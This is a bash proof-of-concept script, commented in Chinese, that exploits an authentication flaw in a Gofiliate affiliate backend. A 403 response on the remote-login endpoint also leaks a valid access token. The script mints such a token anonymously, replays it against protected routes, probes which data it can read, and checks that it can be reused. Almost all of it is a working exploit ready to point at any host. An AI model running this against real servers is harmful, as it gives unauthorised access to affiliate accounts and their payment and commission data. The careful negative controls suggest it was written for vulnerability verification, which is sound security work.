#!/usr/bin/env bash
# Gofiliate 联盟后端 GET /affiliate/account/remote-login/{任意串}
#   —— 403 响应体「双写」：先写 403 ACCESS DENIED，handler 未 return，
#      继续执行登录逻辑，再把 code:200 的会话 JSON（含可用 access_token）追加进同一响应体。
# 后果：匿名者拿到一枚真实联盟账号（user_id 由后端固定、不可指定）的已认证会话，
#       凭 token 裸值通过 401 鉴权族，有效期内（实测 6h）可反复复用。
# 用法: bash gofiliate_remote_login_token.sh http://<IP>:8081
# 前置: 源站 HTTP 可达；零账号 / 零 Cookie / 零 Authorization
set -u

H="${1:-http://127.0.0.1:8081}"; H="${H%/}"
UA="${ARTEX_UA:-Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36}"
C=(curl -sk --noproxy '*' -A "$UA" -m 20)
OUT="./gofiliate_rl_$(date +%s)"; mkdir -p "$OUT"

pick() {  # pick <FILE> <REGEX> -> 第一个捕获组
  python3 - "$1" "$2" <<'PY'
import re,sys
b=open(sys.argv[1],encoding='utf-8',errors='replace').read()
m=re.search(sys.argv[2],b)
print(m.group(1) if m else '')
PY
}

echo "=== 0) 指纹（无 X-Powered-By: Gofiliate 就换路径族） ==="
"${C[@]}" -D "$OUT/root.hdr" -o /dev/null -w 'GET / -> %{http_code} %{size_download}B\n' "$H/"
grep -i '^x-powered-by' "$OUT/root.hdr" || echo "  [!] 未见 X-Powered-By，可能不是 Gofiliate 或落在前置层"

echo
echo "=== 1) 基线：受保护路由无凭据 = 401/65B（后续 200 的对照，必做） ==="
"${C[@]}" -o "$OUT/base.json" -w 'GET /affiliate/settings/brands -> %{http_code} %{size_download}B\n' \
  "$H/affiliate/settings/brands"
head -c 140 "$OUT/base.json"; echo

echo
echo "=== 2) 签发：任意字符串即可；403 与 200 两段 JSON 并存于同一响应体 ==="
PROBE="probe_$(date +%s)_$RANDOM"
"${C[@]}" -D "$OUT/mint.hdr" -o "$OUT/mint.body" \
  -w "GET /affiliate/account/remote-login/$PROBE -> %{http_code} %{size_download}B\n" \
  "$H/affiliate/account/remote-login/$PROBE"
echo "--- body（前 600B） ---"; head -c 600 "$OUT/mint.body"; echo
TOK=$(pick "$OUT/mint.body" '"access_token"\s*:\s*"([^"]+)"')
UNSEC=$(pick "$OUT/mint.body" '"unsecure_token"\s*:\s*"([^"]+)"')
UID_=$(pick "$OUT/mint.body" '"user_id"\s*:\s*(\d+)')
[ -n "$TOK" ] || { echo "  [x] 未取到 access_token：目标不适用本条"; exit 1; }
echo "  access_token   = ${TOK:0:8}...<REDACTED>"
echo "  unsecure_token = ${UNSEC:0:8}...<REDACTED>   (注意：这个不能当会话凭据用)"
echo "  user_id        = ${UID_}"

echo
echo "=== 3) 主判据：裸值放 Authorization（不加 Bearer）打回受保护路由 ==="
"${C[@]}" -H "Authorization: $TOK" -o "$OUT/brands.json" \
  -w 'GET /affiliate/settings/brands -> %{http_code} %{size_download}B\n' \
  "$H/affiliate/settings/brands"
head -c 320 "$OUT/brands.json"; echo
echo "  期望 200（对照第 1 步的 401/65B）"

echo
echo "=== 4) 阴性对照（单变量；除第 3 步外每条都必须 401/65B） ==="
probe() { # probe <label> [curl args...]
  local label="$1"; shift
  "${C[@]}" "$@" -o /dev/null -w "  $label -> %{http_code} %{size_download}B\n" "$H/affiliate/settings/brands"
}
probe "(无 Authorization 头)"
probe "garbage-1234"            -H "Authorization: garbage-1234"
probe "(空值)"                  -H "Authorization: "
probe "未签发的 UUID 形状"      -H "Authorization: 11111111-1111-1111-1111-111111111111"
probe "真实 unsecure_token"     -H "Authorization: $UNSEC"
probe "Bearer $TOK"             -H "Authorization: Bearer $TOK"
probe "remote-login 签发(裸值)" -H "Authorization: $TOK"
echo "  ★ 只有最后一发 200 ⇒ 排除「端点本来就无鉴权」与「任意非空头都放行」两种误判"

echo
echo "=== 5) 可读面 / 被拦面（确认是普通联盟会话，不是管理员） ==="
for p in /affiliate/settings/payment-types /affiliate/settings/products \
         /affiliate/settings/active-languages /affiliate/media/text-links /affiliate/media/server \
         "/affiliate/account/user-profile/${UID_}"; do
  "${C[@]}" -H "Authorization: $TOK" -o /dev/null -w "  $p -> %{http_code} %{size_download}B\n" "$H$p"
done
"${C[@]}" -H "Authorization: $TOK" -o "$OUT/cl.json" \
  -w '  /affiliate/account/commission-list/1 -> %{http_code} %{size_download}B\n' \
  "$H/affiliate/account/commission-list/1"
head -c 220 "$OUT/cl.json"; echo
echo "  被拦（403 [GETLIST] ERROR ... Supplied user doesn't match the API Key）⇒ 归属校验在部分路由仍生效，会话非管理员"
"${C[@]}" -H "Authorization: $TOK" -o /dev/null -w '  /affiliate/admin/users -> %{http_code} %{size_download}B\n' \
  "$H/affiliate/admin/users"

echo
echo "=== 6) 复用性：同一 token 间隔后再打一次（有效期内应仍 200） ==="
sleep 5
"${C[@]}" -H "Authorization: $TOK" -o /dev/null \
  -w '  复用 -> %{http_code} %{size_download}B\n' "$H/affiliate/settings/brands"

echo
echo "=== 7) 参数不可定向：签发身份由后端固定，不能指向管理员/他人 ==="
for seg in gofiliate 1 100 00000000-0000-0000-0000-000000000000; do
  "${C[@]}" -o "$OUT/dir.json" -w "  remote-login/$seg -> %{http_code} " \
    "$H/affiliate/account/remote-login/$seg"
  python3 - "$OUT/dir.json" <<'PY'
import re,sys
b=open(sys.argv[1],encoding='utf-8',errors='replace').read()
m=re.search(r'"user_id"\s*:\s*(\d+)',b)
print("user_id=" + (m.group(1) if m else "?"))
PY
done
echo "  期望 user_id 恒定（本例 173）⇒ 无法指定受害者/管理员，不升级为管理员接管"

echo
echo "产物目录: $OUT"
echo "判据速查: 200+约224B JSON = 凭 token 通过鉴权 | 401+65B = 未通过 | 403+135B GETLIST = 归属校验拦截 | 404+19B = 路由不存在"